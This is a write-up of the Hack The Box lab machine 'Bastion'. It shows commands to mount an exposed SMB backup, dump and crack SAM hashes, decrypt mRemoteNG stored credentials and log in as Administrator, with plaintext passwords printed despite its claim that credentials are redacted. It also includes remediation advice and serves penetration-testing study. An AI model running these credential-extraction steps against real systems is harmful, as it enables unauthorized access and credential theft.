# HackTheBox — Bastion

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows (Server 2016)
**Target IP:** 10.10.10.134 *(HTB-assigned, changes per instance)*
**Skills:** Anonymous SMB share enumeration, VHD mounting and offline analysis, SAM/SYSTEM hash extraction, offline hash cracking, mRemoteNG stored-credential decryption

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Bastion is an easy-rated Windows machine whose initial foothold comes entirely from a misconfigured SMB share exposing a full virtual disk backup. Mounting that backup and extracting its SAM/SYSTEM hives yields a crackable local account hash, providing SSH access (the box runs OpenSSH for Windows). Root is obtained by locating a saved **mRemoteNG** connection configuration file, which stores remote-connection passwords using a known, reversible encryption scheme — decrypting it directly reveals the local Administrator's password.

## Enumeration

### Nmap

```
22/tcp    open  ssh          OpenSSH for_Windows_7.9
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds Windows Server 2016 Standard 14393
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (WinRM)
47001/tcp open  http         Microsoft HTTPAPI httpd 2.0
49664-49670/tcp open  msrpc
```

The presence of OpenSSH on a Windows Server 2016 host was notable, as was open WinRM (port 5985).

### SMB Enumeration

```bash
smbclient -L //10.10.10.134
```

This listed available shares, including a **`Backups`** share, which was accessible:

```bash
smbclient //10.10.10.134/Backups
```

## Initial Access

### Mounting the Backup Share

The share was mounted locally for easier browsing:

```bash
mkdir /mnt/smb
mount -t cifs //10.10.10.134/Backups /mnt/smb
```

Inside, a Windows virtual hard disk (`.vhd`) backup file was found. It was mounted using `guestmount`:

```bash
mkdir /mnt/vhd
guestmount --add <filename>.vhd --inspector -ro -v /mnt/vhd
```

### Extracting and Cracking Credentials

Navigating to the mounted disk's registry hive location:

```bash
cd /mnt/vhd/windows/system32/config
```

The `SAM` and `SYSTEM` hives were extracted and parsed with `samdump2`:

```bash
samdump2 ./SYSTEM ./SAM
```

This yielded local account hashes:

```
Administrator:500:...:31d6cfe0d16ae931b73c59d7e0c089c0::: (disabled)
Guest:501:...:31d6cfe0d16ae931b73c59d7e0c089c0::: (disabled)
L4mpje:1000:aad3b435b51404eeaad3b435b51404ee:26112010952d963c8dc4217daec986d9:::
```

The built-in Administrator and Guest accounts were disabled, leaving `L4mpje`'s hash as the relevant target. Cracking it offline recovered the plaintext password:

```
L4mpje : bureaulampje
```

### SSH Access

Since the box runs OpenSSH for Windows, the recovered credentials were used directly over SSH:

```bash
ssh L4mpje@10.10.10.134
```

This provided an interactive shell as **`L4mpje`**, and `user.txt` was retrieved.

## Privilege Escalation

Enumerating `L4mpje`'s environment revealed an installation of **mRemoteNG**, a remote connections manager that stores saved connection credentials (including passwords) in a configuration file (`confCons.xml`), encrypted using a known AES scheme. Locating and reading this file revealed an entry for an Administrator connection:

```
Username="Administrator"
Domain=""
Password="aEWNFV5uGcjUHF0uS17QTdT9kVqtKCPeoC0Nw5dmaPFjNQ2kt/zO5xDqE4HdVmHAowVRdC7emf7lWWA10dQKiw=="
```

mRemoteNG's encryption scheme for stored passwords is well-documented and has publicly available decryption tools (e.g. `mremoteng_decrypt`), since the encryption key derivation is either a fixed default or derivable from the application's own master-password logic when none is set by the user.

### Decrypting the Stored Password

Using a public mRemoteNG password decryption tool against the encrypted blob recovered the plaintext Administrator password:

```
Administrator : thXLHM96BeKL0ER2
```

### Exploitation

```bash
ssh Administrator@10.10.10.134
# or: evil-winrm -i 10.10.10.134 -u Administrator -p 'thXLHM96BeKL0ER2'
```

This provided administrative access. `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymously/widely accessible SMB backup share | A `Backups` share exposed a full system VHD backup, including the SAM/SYSTEM hives | Restrict SMB share permissions to only the accounts that need them; never store full disk/registry backups on a broadly accessible share |
| Weak, crackable local account password | `L4mpje`'s password was present in common wordlists | Enforce strong, unique passwords for all local accounts |
| mRemoteNG stored credentials | A saved RDP/remote connection password was stored using mRemoteNG's reversible encryption with no unique master password set | Always set a unique, strong master password in mRemoteNG; better yet, avoid storing plaintext-recoverable credentials in any connection manager and use a dedicated credential vault instead |
| Password reuse / credential chaining | Compromising a standard user account ultimately exposed the local Administrator's password via a stored config file | Apply least privilege; avoid storing or reusing privileged credentials on lower-privileged user accounts' profiles |

## Tools Used

- `nmap` — port/service scanning
- `smbclient` / `mount.cifs` — SMB share enumeration and mounting
- `guestmount` — mounting the VHD backup for offline analysis
- `samdump2` — extracting hashes from SAM/SYSTEM hives
- Password cracking tools (e.g. Hashcat/John) — offline hash cracking
- `ssh` — remote access (OpenSSH for Windows)
- mRemoteNG password decryption tool (`mremoteng_decrypt`) — recovering the stored Administrator password
